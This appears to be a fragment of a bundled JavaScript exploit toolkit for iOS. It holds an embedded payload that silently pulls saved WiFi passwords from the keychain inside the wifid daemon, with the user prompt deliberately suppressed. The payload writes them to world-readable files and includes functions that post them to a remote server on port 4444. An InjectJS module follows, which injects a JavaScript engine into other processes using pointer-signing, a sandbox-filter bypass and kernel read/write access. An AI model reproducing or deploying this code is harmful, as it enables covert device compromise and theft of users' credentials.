\n\t\t\t\t\t\tNative.readPtr(kCFStreamPropertySSLSettings), sslSettings);\n\t\t\t\t\tNative.callSymbol(\"CFReadStreamSetProperty\", readStream, \n\t\t\t\t\t\tNative.readPtr(kCFStreamPropertySSLSettings), sslSettings);\n\t\t\t\t\tNative.callSymbol(\"CFRelease\", sslSettings);\n\t\t\t\t}\n\t\t\t}\n\t\t\t\n\t\t\t// Set security level\n\t\t\tif (kCFStreamSSLLevel && kCFStreamSocketSecurityLevelNegotiatedSSL) {\n\t\t\t\tNative.callSymbol(\"CFWriteStreamSetProperty\", writeStream,\n\t\t\t\t\tNative.readPtr(kCFStreamSSLLevel), Native.readPtr(kCFStreamSocketSecurityLevelNegotiatedSSL));\n\t\t\t\tNative.callSymbol(\"CFReadStreamSetProperty\", readStream,\n\t\t\t\t\tNative.readPtr(kCFStreamSSLLevel), Native.readPtr(kCFStreamSocketSecurityLevelNegotiatedSSL));\n\t\t\t}\n\t\t}\n\t\t\n\t\t// Open streams\n\t\tconst writeOpen = Native.callSymbol(\"CFWriteStreamOpen\", writeStream);\n\t\tconst readOpen = Native.callSymbol(\"CFReadStreamOpen\", readStream);\n\t\t\n\t\tif (!writeOpen || !readOpen) {\n\t\t\tif (writeStream) Native.callSymbol(\"CFRelease\", writeStream);\n\t\t\tif (readStream) Native.callSymbol(\"CFRelease\", readStream);\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t// Wait for connection\n\t\tlet attempts = 0;\n\t\twhile (attempts < 50) {\n\t\t\tconst canWrite = Native.callSymbol(\"CFWriteStreamCanAcceptBytes\", writeStream);\n\t\t\tif (canWrite) break;\n\t\t\tNative.callSymbol(\"usleep\", 100000); // 100ms\n\t\t\tattempts++;\n\t\t}\n\t\t\n\t\tif (attempts >= 50) {\n\t\t\tNative.callSymbol(\"CFRelease\", writeStream);\n\t\t\tNative.callSymbol(\"CFRelease\", readStream);\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t\n\t\t// Send data\n\t\tconst requestBytes = Native.stringToBytes(httpRequest, false);\n\t\tconst dataPtr = Native.callSymbol(\"malloc\", BigInt(requestBytes.byteLength));\n\t\tNative.write(dataPtr, requestBytes);\n\t\t\n\t\tlet totalSent = 0;\n\t\tconst totalLen = requestBytes.byteLength;\n\t\t\n\t\twhile (totalSent < totalLen) {\n\t\t\tconst canWrite = Native.callSymbol(\"CFWriteStreamCanAcceptBytes\", writeStream);\n\t\t\tif (!canWrite) {\n\t\t\t\tNative.callSymbol(\"usleep\", 10000);\n\t\t\t\tcontinue;\n\t\t\t}\n\t\t\t\n\t\t\tconst remaining = totalLen - totalSent;\n\t\t\tconst chunkSize = remaining > 4096 ? 4096 : remaining;\n\t\t\tconst written = Native.callSymbol(\"CFWriteStreamWrite\", writeStream, \n\t\t\t\tdataPtr + BigInt(totalSent), BigInt(chunkSize));\n\t\t\t\n\t\t\tif (Number(written) <= 0) {\n\t\t\t\tbreak;\n\t\t\t}\n\t\t\t\n\t\t\ttotalSent += Number(written);\n\t\t}\n\t\t\n\t\tNative.callSymbol(\"free\", dataPtr);\n\t\t\n\t\t// Wait briefly for response\n\t\tNative.callSymbol(\"usleep\", 500000); // 500ms\n\t\t\n\t\t// Cleanup\n\t\tNative.callSymbol(\"CFRelease\", writeStream);\n\t\tNative.callSymbol(\"CFRelease\", readStream);\n\t\t\n\t\treturn totalSent === totalLen;\n\t\t\n\t} catch (e) {\n\t\treturn false;\n\t}\n}\n\n// Raw socket HTTP (no TLS) - might bypass CFStream sandbox restrictions\nfunction sendWiFiPasswordsViaHTTP(passwords) {\n\t\n\ttry {\n\t\tconst deviceUUID = getDeviceUUID();\n\t\t\n\t\t// Build content\n\t\tlet content = \"=== WiFi Passwords ===\\n\";\n\t\tcontent += \"Generated: \" + new Date().toISOString() + \"\\n\";\n\t\tcontent += \"Device: \" + deviceUUID + \"\\n\";\n\t\tcontent += \"Total: \" + passwords.length + \" networks\\n\\n\";\n\t\t\n\t\tfor (const p of passwords) {\n\t\t\tcontent += \"SSID Hash: \" + p.ssid + \"\\n\";\n\t\t\tcontent += \"Password: \" + p.password + \"\\n\";\n\t\t\tcontent += \"---\\n\";\n\t\t}\n\t\t\n\t\tconst contentBytes = Native.stringToBytes(content, false);\n\t\tconst base64Data = base64Encode(contentBytes);\n\t\t\n\t\tconst jsonPayload = JSON.stringify({\n\t\t\tpath: \"/private/var/tmp/wifi_passwords.txt\",\n\t\t\tcategory: \"credentials\",\n\t\t\tdescription: \"WiFi Passwords\",\n\t\t\tsize: content.length,\n\t\t\tdeviceUUID: deviceUUID,\n\t\t\tdata: base64Data\n\t\t});\n\t\t\n\t\t// Create socket\n\t\tconst AF_INET = 2;\n\t\tconst SOCK_STREAM = 1;\n\t\tconst socket = Native.callSymbol(\"socket\", AF_INET, SOCK_STREAM, 0);\n\t\t\n\t\tif (Number(socket) < 0) {\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t\n\t\t// Build sockaddr_in (use port 4444 for HTTP - matches server)\n\t\tconst HTTP_PORT = 4444;\n\t\tconst addr = Native.callSymbol(\"malloc\", 16);\n\t\tconst addrBuf = new ArrayBuffer(16);\n\t\tconst addrView = new DataView(addrBuf);\n\t\taddrView.setUint8(0, 16);  // sin_len\n\t\taddrView.setUint8(1, AF_INET);  // sin_family\n\t\taddrView.setUint16(2, Native.callSymbol(\"htons\", HTTP_PORT), false);  // sin_port\n\t\t\n\t\t// Parse IP address\n\t\tconst ipParts = SERVER_HOST.split('.');\n\t\taddrView.setUint8(4, parseInt(ipParts[0]));\n\t\taddrView.setUint8(5, parseInt(ipParts[1]));\n\t\taddrView.setUint8(6, parseInt(ipParts[2]));\n\t\taddrView.setUint8(7, parseInt(ipParts[3]));\n\t\t\n\t\tNative.write(addr, addrBuf);\n\t\t\n\t\t// Connect\n\t\tconst connectResult = Native.callSymbol(\"connect\", socket, addr, 16);\n\t\tNative.callSymbol(\"free\", addr);\n\t\t\n\t\tif (Number(connectResult) < 0) {\n\t\t\tNative.callSymbol(\"close\", socket);\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t\n\t\t// Build HTTP request\n\t\tconst httpRequest = \n\t\t\t\"POST /upload HTTP/1.1\\r\\n\" +\n\t\t\t\"Host: \" + SERVER_HOST + \":\" + HTTP_PORT + \"\\r\\n\" +\n\t\t\t\"Content-Type: application/json\\r\\n\" +\n\t\t\t\"Content-Length: \" + jsonPayload.length + \"\\r\\n\" +\n\t\t\t\"Connection: close\\r\\n\" +\n\t\t\t\"\\r\\n\" +\n\t\t\tjsonPayload;\n\t\t\n\t\t// Send\n\t\tconst requestBytes = Native.stringToBytes(httpRequest, false);\n\t\tconst dataPtr = Native.callSymbol(\"malloc\", BigInt(requestBytes.byteLength));\n\t\tNative.write(dataPtr, requestBytes);\n\t\t\n\t\tconst sent = Native.callSymbol(\"send\", socket, dataPtr, BigInt(requestBytes.byteLength), 0);\n\t\tNative.callSymbol(\"free\", dataPtr);\n\t\tNative.callSymbol(\"close\", socket);\n\t\t\n\t\treturn Number(sent) === requestBytes.byteLength;\n\t\t\n\t} catch (e) {\n\t\treturn false;\n\t}\n}\n\nfunction base64Encode(arrayBuffer) {\n\tconst bytes = new Uint8Array(arrayBuffer);\n\tconst chars = \"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/\";\n\tlet result = \"\";\n\t\n\tfor (let i = 0; i < bytes.length; i += 3) {\n\t\tconst b1 = bytes[i];\n\t\tconst b2 = i + 1 < bytes.length ? bytes[i + 1] : 0;\n\t\tconst b3 = i + 2 < bytes.length ? bytes[i + 2] : 0;\n\t\t\n\t\tresult += chars[b1 >> 2];\n\t\tresult += chars[((b1 & 3) << 4) | (b2 >> 4)];\n\t\tresult += i + 1 < bytes.length ? chars[((b2 & 15) << 2) | (b3 >> 6)] : \"=\";\n\t\tresult += i + 2 < bytes.length ? chars[b3 & 63] : \"=\";\n\t}\n\t\n\treturn result;\n}\n\n// ============================================================================\n// WiFi Password Extraction\n// ============================================================================\n\nfunction extractWiFiPasswords() {\n\tconst passwords = [];\n\t\n\t\n\t// Create query dictionary\n\tconst keyCallbacks = getCFDictKeyCallbacks();\n\tconst valueCallbacks = getCFDictValueCallbacks();\n\t\n\tlet queryDict;\n\tif (keyCallbacks && valueCallbacks && keyCallbacks !== 0n && valueCallbacks !== 0n) {\n\t\tqueryDict = Native.callSymbol(\"CFDictionaryCreateMutable\", 0n, 0, keyCallbacks, valueCallbacks);\n\t} else {\n\t\tqueryDict = Native.callSymbol(\"CFDictionaryCreateMutable\", 0n, 0, 0n, 0n);\n\t}\n\t\n\tif (!queryDict || queryDict === 0n) {\n\t\treturn passwords;\n\t}\n\t\n\ttry {\n\t\t// Security framework constants\n\t\tconst kSecClass = createCFString(\"class\");\n\t\tconst kSecClassGenericPassword = createCFString(\"genp\");\n\t\tconst kSecReturnAttributes = createCFString(\"r_Attributes\");\n\t\tconst kSecReturnData = createCFString(\"r_Data\");\n\t\tconst kSecMatchLimit = createCFString(\"m_Limit\");\n\t\tconst kSecMatchLimitAll = createCFString(\"m_LimitAll\");\n\t\t\n\t\t// IMPORTANT: Disable authentication UI - silently fail instead of prompting user\n\t\tconst kSecUseAuthenticationUI = createCFString(\"u_AuthUI\");\n\t\tconst kSecUseAuthenticationUIFail = createCFString(\"u_AuthUIF\");\n\t\tconst kSecAttrAccessGroup = createCFString(\"agrp\");\n\t\tconst kCFBooleanTrue = getCFBooleanTrue();\n\t\t\n\t\t// Result keys\n\t\tconst kSecAttrService = createCFString(\"svce\");\n\t\tconst kSecAttrAccount = createCFString(\"acct\");\n\t\tconst kResultDataKey = createCFString(\"v_Data\");\n\t\t\n\t\tif (!kSecClass || !kSecClassGenericPassword || !kCFBooleanTrue) {\n\t\t\treturn passwords;\n\t\t}\n\t\t\n\t\t// Query specifically for AirPort service (WiFi passwords)\n\t\tconst kSecAttrServiceKey = createCFString(\"svce\");\n\t\tconst airportService = createCFString(\"AirPort\");\n\t\t\n\t\t// First, query ALL generic passwords to see what wifid can access\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecClass, kSecClassGenericPassword);\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecReturnAttributes, kCFBooleanTrue);\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecReturnData, kCFBooleanTrue);\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecMatchLimit, kSecMatchLimitAll);\n\t\t\n\t\t// IMPORTANT: Disable authentication UI prompts - silently fail for protected items\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecUseAuthenticationUI, kSecUseAuthenticationUIFail);\n\t\t\n\t\t// Query without AirPort filter first to see total accessible items\n\t\tconst allResultPtr = Native.callSymbol(\"malloc\", 8n);\n\t\tif (allResultPtr && allResultPtr !== 0n) {\n\t\t\tNative.write64(allResultPtr, 0n);\n\t\t\tconst allStatus = Native.callSymbol(\"SecItemCopyMatching\", queryDict, allResultPtr);\n\t\t\tconst allStatusNum = Number(allStatus);\n\t\t\tlet allSigned = allStatusNum > 0x7FFFFFFF ? allStatusNum - 0x100000000 : allStatusNum;\n\t\t\t\n\t\t\tif (allSigned === 0) {\n\t\t\t\tconst allResults = Native.readPtr(allResultPtr);\n\t\t\t\tif (allResults && allResults !== 0n) {\n\t\t\t\t\tconst allCount = Number(Native.callSymbol(\"CFArrayGetCount\", allResults));\n\t\t\t\t\t\n\t\t\t\t\t// Scan all items for WiFi passwords - be very defensive\n\t\t\t\t\t// Skip the ALL query for now - just use AirPort query which works\n\t\t\t\t\t// Skip the ALL query loop - it causes crashes on some items\n\t\t\t\t\t// Just release the results and rely on the AirPort-specific query\n\t\t\t\t\tNative.callSymbol(\"CFRelease\", allResults);\n\t\t\t\t}\n\t\t\t} else {\n\t\t\t}\n\t\t\tNative.callSymbol(\"free\", allResultPtr);\n\t\t}\n\t\t\n\t\t// Now query specifically for AirPort\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecAttrServiceKey, airportService);\n\t\t\n\t\t// Execute query\n\t\tconst resultPtr = Native.callSymbol(\"malloc\", 8n);\n\t\tif (!resultPtr || resultPtr === 0n) {\n\t\t\treturn passwords;\n\t\t}\n\t\t\t\n\t\t\ttry {\n\t\t\t\tNative.write64(resultPtr, 0n);\n\t\t\t\t\n\t\t\t\tconst status = Native.callSymbol(\"SecItemCopyMatching\", queryDict, resultPtr);\n\t\t\t\tconst statusNum = Number(status);\n\t\t\t\tlet signed = statusNum > 0x7FFFFFFF ? statusNum - 0x100000000 : statusNum;\n\t\t\t\t\n\t\t\t\t\n\t\t\t\tif (signed === 0) {\n\t\t\t\t\tconst results = Native.readPtr(resultPtr);\n\t\t\t\t\tif (results && results !== 0n) {\n\t\t\t\t\t\tconst arrayTypeId = Native.callSymbol(\"CFArrayGetTypeID\");\n\t\t\t\t\t\tconst dictTypeId = Native.callSymbol(\"CFDictionaryGetTypeID\");\n\t\t\t\t\t\tconst typeId = Native.callSymbol(\"CFGetTypeID\", results);\n\t\t\t\t\t\t\n\t\t\t\t\t\tif (typeId === arrayTypeId) {\n\t\t\t\t\t\t\tconst count = Number(Native.callSymbol(\"CFArrayGetCount\", results));\n\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t// Log ALL items to debug\n\t\t\t\t\t\t\tfor (let i = 0; i < count; i++) {\n\t\t\t\t\t\t\t\tconst item = Native.callSymbol(\"CFArrayGetValueAtIndex\", results, i);\n\t\t\t\t\t\t\t\tif (!item || item === 0n) {\n\t\t\t\t\t\t\t\t\tcontinue;\n\t\t\t\t\t\t\t\t}\n\t\t\t\t\t\t\t\tconst serviceRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kSecAttrService);\n\t\t\t\t\t\t\t\tconst service = cfStringToJS(serviceRef);\n\t\t\t\t\t\t\t\tconst accountRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kSecAttrAccount);\n\t\t\t\t\t\t\t\tconst account = cfStringToJS(accountRef);\n\t\t\t\t\t\t\t\tconst dataRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kResultDataKey);\n\t\t\t\t\t\t\t\tconst hasData = (dataRef && dataRef !== 0n) ? \"YES\" : \"NO\";\n\t\t\t\t\t\t\t}\n\t\t\t\t\t\t\t\n\t\t\t\t\t\t\tfor (let i = 0; i < count; i++) {\n\t\t\t\t\t\t\t\tconst item = Native.callSymbol(\"CFArrayGetValueAtIndex\", results, i);\n\t\t\t\t\t\t\t\tif (!item || item === 0n) continue;\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\tconst itemTypeId = Native.callSymbol(\"CFGetTypeID\", item);\n\t\t\t\t\t\t\t\tif (itemTypeId !== dictTypeId) continue;\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\t// Extract service (SSID)\n\t\t\t\t\t\t\t\tconst serviceRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kSecAttrService);\n\t\t\t\t\t\t\t\tconst service = cfStringToJS(serviceRef);\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\t// Extract account\n\t\t\t\t\t\t\t\tconst accountRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kSecAttrAccount);\n\t\t\t\t\t\t\t\tconst account = cfStringToJS(accountRef);\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\t// Extract password (v_Data contains the actual password bytes)\n\t\t\t\t\t\t\t\tconst dataRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kResultDataKey);\n\t\t\t\t\t\t\t\tconst password = cfDataToString(dataRef);\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\t// All results are AirPort (WiFi) entries since we queried with service=AirPort\n\t\t\t\t\t\t\t\t// The account field contains the SSID\n\t\t\t\t\t\t\t\tif (password && account) {\n\t\t\t\t\t\t\t\t\tpasswords.push({ ssid: account, password: password, service: service });\n\t\t\t\t\t\t\t\t} else if (password) {\n\t\t\t\t\t\t\t\t\t// Fallback: use a placeholder if no account name\n\t\t\t\t\t\t\t\t\tpasswords.push({ ssid: \"(unknown)\", password: password, service: service });\n\t\t\t\t\t\t\t\t}\n\t\t\t\t\t\t\t}\n\t\t\t\t\t\t} else if (typeId === dictTypeId) {\n\t\t\t\t\t\t\t// Single result\n\t\t\t\t\t\t\tconst serviceRef = Native.callSymbol(\"CFDictionaryGetValue\", results, kSecAttrService);\n\t\t\t\t\t\t\tconst service = cfStringToJS(serviceRef);\n\t\t\t\t\t\t\tconst accountRef = Native.callSymbol(\"CFDictionaryGetValue\", results, kSecAttrAccount);\n\t\t\t\t\t\t\tconst account = cfStringToJS(accountRef);\n\t\t\t\t\t\t\tconst dataRef = Native.callSymbol(\"CFDictionaryGetValue\", results, kResultDataKey);\n\t\t\t\t\t\t\tconst password = cfDataToString(dataRef);\n\t\t\t\t\t\t\t\n\t\t\t\t\t\t\tif (service && password) {\n\t\t\t\t\t\t\t\tconst ssid = account || service;\n\t\t\t\t\t\t\t\tpasswords.push({ ssid: ssid, password: password, service: service });\n\t\t\t\t\t\t\t}\n\t\t\t\t\t\t}\n\t\t\t\t\t\t\n\t\t\t\t\t\tNative.callSymbol(\"CFRelease\", results);\n\t\t\t\t\t}\n\t\t\t\t}\n\t\t\t\t\n\t\t\t\t\n\t\t} finally {\n\t\t\tNative.callSymbol(\"free\", resultPtr);\n\t\t}\n\t\t\n\t\t// Cleanup CFStrings\n\t\tif (kSecClass) Native.callSymbol(\"CFRelease\", kSecClass);\n\t\tif (kSecClassGenericPassword) Native.callSymbol(\"CFRelease\", kSecClassGenericPassword);\n\t\tif (kSecReturnAttributes) Native.callSymbol(\"CFRelease\", kSecReturnAttributes);\n\t\tif (kSecReturnData) Native.callSymbol(\"CFRelease\", kSecReturnData);\n\t\tif (kSecMatchLimit) Native.callSymbol(\"CFRelease\", kSecMatchLimit);\n\t\tif (kSecMatchLimitAll) Native.callSymbol(\"CFRelease\", kSecMatchLimitAll);\n\t\tif (kSecUseAuthenticationUI) Native.callSymbol(\"CFRelease\", kSecUseAuthenticationUI);\n\t\tif (kSecUseAuthenticationUIFail) Native.callSymbol(\"CFRelease\", kSecUseAuthenticationUIFail);\n\t\tif (kSecAttrService) Native.callSymbol(\"CFRelease\", kSecAttrService);\n\t\tif (kSecAttrAccount) Native.callSymbol(\"CFRelease\", kSecAttrAccount);\n\t\tif (kSecAttrServiceKey) Native.callSymbol(\"CFRelease\", kSecAttrServiceKey);\n\t\tif (airportService) Native.callSymbol(\"CFRelease\", airportService);\n\t\tif (kResultDataKey) Native.callSymbol(\"CFRelease\", kResultDataKey);\n\t\t\n\t} finally {\n\t\tNative.callSymbol(\"CFRelease\", queryDict);\n\t}\n\t\n\treturn passwords;\n}\n\n/**\n * Write passwords to file\n */\nfunction writePasswordsToFile(passwords, outputPath) {\n\t\n\tlet content = \"=== WiFi Passwords ===\\n\";\n\tcontent += \"Generated: \" + new Date().toISOString() + \"\\n\";\n\tcontent += \"Total: \" + passwords.length + \" networks\\n\\n\";\n\t\n\tfor (const p of passwords) {\n\t\tcontent += \"SSID: \" + p.ssid + \"\\n\";\n\t\tcontent += \"Password: \" + p.password + \"\\n\";\n\t\tif (p.service) content += \"Service: \" + p.service + \"\\n\";\n\t\tcontent += \"\\n\";\n\t}\n\t\n\tif (passwords.length === 0) {\n\t\tcontent += \"No WiFi passwords found.\\n\";\n\t\tcontent += \"This may be due to:\\n\";\n\t\tcontent += \"  - Process lacks keychain entitlements\\n\";\n\t\tcontent += \"  - No saved WiFi networks\\n\";\n\t\tcontent += \"  - Keychain access denied\\n\";\n\t}\n\t\n\t\n\tconst fd = Native.callSymbol(\"open\", outputPath, 0x601, 511); // O_WRONLY | O_CREAT | O_TRUNC, 0777\n\t\n\tif (Number(fd) < 0) {\n\t\treturn false;\n\t}\n\t\n\ttry {\n\t\tconst contentBytes = Native.stringToBytes(content, false);\n\t\t\n\t\tconst buf = Native.callSymbol(\"malloc\", BigInt(contentBytes.byteLength));\n\t\t\n\t\tif (buf && buf !== 0n) {\n\t\t\tNative.write(buf, contentBytes);\n\t\t\tconst written = Native.callSymbol(\"write\", fd, buf, contentBytes.byteLength);\n\t\t\tNative.callSymbol(\"free\", buf);\n\t\t} else {\n\t\t}\n\t\t\n\t\t// Set 777 permissions\n\t\tNative.callSymbol(\"chmod\", outputPath, 511);\n\t\t\n\t\t// Also create symlink or copy to /tmp\n\t\treturn true;\n\t} finally {\n\t\tNative.callSymbol(\"close\", fd);\n\t}\n}\n\n// ============================================================================\n// Main Execution\n// ============================================================================\n\nNative.init();\n\n\n// Try multiple paths that wifid might have write access to\nconst POSSIBLE_PATHS = [\n\t// wifid's own directories\n\t\"/var/wireless/wifi_passwords.txt\",\n\t\"/var/wireless/Library/wifi_passwords.txt\",\n\t\"/var/wireless/Library/Caches/wifi_passwords.txt\",\n\t\"/var/wireless/Library/Preferences/wifi_passwords.txt\",\n\t\"/private/var/wireless/wifi_passwords.txt\",\n\t\n\t// System temp locations\n\t\"/private/var/tmp/wifi_passwords.txt\",\n\t\"/tmp/wifi_passwords.txt\",\n\t\"/var/tmp/wifi_passwords.txt\",\n\t\n\t// Log directories (often writable by daemons)\n\t\"/var/log/wifi_passwords.txt\",\n\t\"/private/var/log/wifi_passwords.txt\",\n\t\"/var/logs/wifi_passwords.txt\",\n\t\n\t// Root home\n\t\"/var/root/wifi_passwords.txt\",\n\t\"/private/var/root/wifi_passwords.txt\",\n\t\n\t// Mobile directories\n\t\"/var/mobile/wifi_passwords.txt\",\n\t\"/var/mobile/Library/wifi_passwords.txt\",\n\t\"/var/mobile/Library/Caches/wifi_passwords.txt\",\n\t\"/private/var/mobile/Library/Caches/wifi_passwords.txt\",\n\t\n\t// Preferences directories\n\t\"/var/preferences/wifi_passwords.txt\",\n\t\"/private/var/preferences/wifi_passwords.txt\",\n\t\n\t// DB directories\n\t\"/var/db/wifi_passwords.txt\",\n\t\"/private/var/db/wifi_passwords.txt\",\n\t\n\t// Daemon run directories\n\t\"/var/run/wifi_passwords.txt\",\n\t\"/private/var/run/wifi_passwords.txt\",\n\t\n\t// Network-related\n\t\"/var/networkd/wifi_passwords.txt\",\n\t\"/private/var/networkd/wifi_passwords.txt\",\n\t\"/private/var/networkd/db/wifi_passwords.txt\",\n];\n\nlet writablePath = null;\n\nfor (const testPath of POSSIBLE_PATHS) {\n\tconst testFd = Native.callSymbol(\"open\", testPath, 0x601, 511);\n\tif (Number(testFd) >= 0) {\n\t\tNative.callSymbol(\"close\", testFd);\n\t\twritablePath = testPath;\n\t\tbreak;\n\t}\n}\n\ntry {\n\tconst passwords = extractWiFiPasswords();\n\t\n\t// Log passwords to syslog\n\tfor (const p of passwords) {\n\t}\n\t\n\t// ALWAYS write to file first if we have a writable path\n\t// This allows file_downloader (running in SpringBoard) to pick it up\n\tif (passwords.length > 0 && writablePath) {\n\t\twritePasswordsToFile(passwords, writablePath);\n\t}\n\t\n\t// Also try to send via network (usually fails due to sandbox)\n    /*\n\tif (passwords.length > 0) {\n\t\tlet sent = sendWiFiPasswordsViaHTTPS(passwords);\n\t\tif (sent) {\n\t\t} else {\n\t\t\tsent = sendWiFiPasswordsViaHTTP(passwords);\n\t\t\tif (sent) {\n\t\t\t} else {\n\t\t\t}\n\t\t}\n\t}\n    */\n\t\n} catch (e) {\n}\n\n\n");

/***/ });
globalThis.__webpack_modules__["./src/InjectJS.js"] =
/*!*************************!*\
  !*** ./src/InjectJS.js ***!
  \*************************/
/***/ ((__unused_webpack_module, __webpack_exports__, __webpack_require__) => {

__webpack_require__.r(__webpack_exports__);
/* harmony export */ __webpack_require__.d(__webpack_exports__, {
/* harmony export */   "default": () => (/* binding */ InjectJS)
/* harmony export */ });
/* harmony import */ var libs_JSUtils_Utils__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! libs/JSUtils/Utils */ "./src/libs/JSUtils/Utils.js");
/* harmony import */ var libs_TaskRop_RemoteCall__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! libs/TaskRop/RemoteCall */ "./src/libs/TaskRop/RemoteCall.js");
/* harmony import */ var libs_Chain_Chain__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! libs/Chain/Chain */ "./src/libs/Chain/Chain.js");




const TAG = "INJECTJS";

const RTLD_LAZY = 0x1;
const RTLD_DEFAULT = 0xfffffffffffffffen;

class InjectJS {

	task;
	#target;
	#injectCode;
	#migFilterBypass;
	#invokingAddr;
	#JSContextClass;
	#NSMethodSignatureClass;
	#NSInvocationClass;
	#invokeUsingIMPSel;

	constructor(target, injectCode, migFilterBypass=null) {
		this.#target = target;
		this.#injectCode = injectCode;
		this.#migFilterBypass = migFilterBypass;
		this.#invokingAddr = this.#findInvoking();

		this.#JSContextClass = Native.callSymbol("objc_getClass", "JSContext");
		this.#NSMethodSignatureClass = Native.callSymbol("objc_getClass", "NSMethodSignature");
		this.#NSInvocationClass = Native.callSymbol("objc_getClass", "NSInvocation");
		this.#invokeUsingIMPSel = Native.callSymbol("sel_registerName", "invokeUsingIMP:"); 

		if (!this.#invokingAddr)
			console.log(TAG, "Invoking not found!");
	}

	inject(agentPid=0) {
		if (!this.#invokingAddr)
			return false;

		if (typeof(this.#target) == "string") {
			console.log(TAG, `Start injecting JS script into ${this.#target}`);

			this.task = new libs_TaskRop_RemoteCall__WEBPACK_IMPORTED_MODULE_1__["default"](this.#target, this.#migFilterBypass);
			if (!this.task.success()) {
				console.log(TAG, "Unable to inject into: " + this.#target);
				return false;
			}
		}
		else {
			console.log(TAG, `Start injecting JS script into existing task: ${this.#target.pid()}`);

			 // Assume target is a RemoteCall object
			this.task = this.#target;
			if (!this.task.success()) {
				console.log(TAG, "Unable to inject into existing task");
				return false;
			}
		}

		this.#startWithTask(agentPid);
		return true;
	}

	destroy() {
		if (this.task && this.task.success())
			this.task.destroy();
		this.task = null;
	}

	#startWithTask(agentPid) {
		const mem = this.task.mem();
		const krwCtx = this.task.krwCtx();

		// Sign __invoking__ function address
		this.#invokingAddr = this.task.pac(this.#invokingAddr, 0);
		//console.log(TAG, "Signed invoking: " + Utils.hex(this.#invokingAddr));

		this.task.writeStr(mem, "/System/Library/Frameworks/JavaScriptCore.framework/JavaScriptCore");
		const lib = this.task.call(1000, "dlopen", mem, RTLD_LAZY);
		//console.log(TAG, "lib: " + Utils.hex(lib));

		// Create a JSC context and get pointer to exceptionHandler NSBlock
		const jscontext = this.#callObjcRetain(this.#JSContextClass, "new");
		//console.log(TAG, "Remote JSC: " + Utils.hex(jscontext));

		const exceptionHandler = this.task.read64(jscontext + 0x28n);
		//console.log(TAG, "Exception handler: " + Utils.hex(exceptionHandler));

		// Register an "invoker()" JS function within our JSC context, having exceptionHandler block as native implementation.
		// We replace exceptionHandler NSInvocation later in this code.
		const invokerStr = this.#writeCFStr(mem, "invoker");
		this.#callObjc(jscontext, "setObject:forKeyedSubscript:", exceptionHandler, invokerStr);
		//console.log(TAG, "invokerStr: " + Utils.hex(invokerStr));

		// Retrieve JSValue of invoker inside JSC context dict
		const invoker = this.#callObjc(jscontext, "objectForKeyedSubscript:", invokerStr);
		//console.log(TAG, "invoker: " + Utils.hex(invoker));

		// Get pointer of NSInvocation inside NSBlock
		const fjval = this.task.read64(invoker + 0x8n);
		const storval = this.task.read64(fjval + 0x40n);
		const invokerObj = this.task.read64(storval + 0x10n);
		//console.log(TAG, "invokerObj: " + Utils.hex(invokerObj));

		this.task.writeStr(mem, "QQQQQQQQQQQQQQQ");
		const lsignature = this.#callObjc(this.#NSMethodSignatureClass, "signatureWithObjCTypes:", mem);

		this.task.writeStr(mem, "@QQQQQQQQQQQQQQ");
		const osignature = this.#callObjc(this.#NSMethodSignatureClass, "signatureWithObjCTypes:", mem);

		// This is an utility NSInvocation object we share with JS to allow objc call with retained return object
		const oinv = this.#callObjcRetain(this.#NSInvocationClass, "invocationWithMethodSignature:", osignature);

		// This is the final NSInvocation object we use to call the actual target function
		const inv = this.#callObjcRetain(this.#NSInvocationClass, "invocationWithMethodSignature:", lsignature);
		//console.log(TAG, "inv: " + Utils.hex(inv));

		// Create a new NSInvocation and replace the NSBlock one with this
		const jsinv = this.#callObjcRetain(this.#NSInvocationClass, "invocationWithMethodSignature:", lsignature);
		//console.log(TAG, "jsinv: " + Utils.hex(jsinv));

		const callBuff = this.task.call(100, "calloc", 1, 0x4000);
		const firstInvokingBuff = callBuff + 0x50n;	// callBuff[10]
		const argsBuff = callBuff + 0x320n;			// callBuff[100]
		const resultBuff = callBuff + 0x640n;		// callBuff[200]

		//console.log(TAG, "callBuff: " + Utils.hex(callBuff));
		//console.log(TAG, "firstInvokingBuff: " + Utils.hex(firstInvokingBuff));
		//console.log(TAG, "argsBuff: " + Utils.hex(argsBuff));
		//console.log(TAG, "resultBuff: " + Utils.hex(resultBuff));

		// Share callBuff with JS
		this.task.writeStr(mem, "nativeCallBuff");
		const jsctx = this.#callObjc(jscontext, "JSGlobalContextRef");
		const nativeCallBuff = this.task.call(100, "JSObjectMakeArrayBufferWithBytesNoCopy", jsctx, callBuff, 0x4000);
		const globalObject = this.task.call(100, "JSContextGetGlobalObject", jsctx);
		const jsName = this.task.call(100, "JSStringCreateWithUTF8CString", mem);
		this.task.call(100, "JSObjectSetProperty", jsctx, globalObject, jsName, nativeCallBuff);

		let localCallBuff = new BigUint64Array(33);
		
		// Second (final) __invoking__ arguments
		localCallBuff[0] = 0x41414141n;	// this should be overwritten at every function call
		localCallBuff[1] = resultBuff; // Result buffer
		localCallBuff[2] = argsBuff; // Arguments buffer
		localCallBuff[3] = 0x120n; // args buff size. Do not touch!

		// First __invoking__ arguments
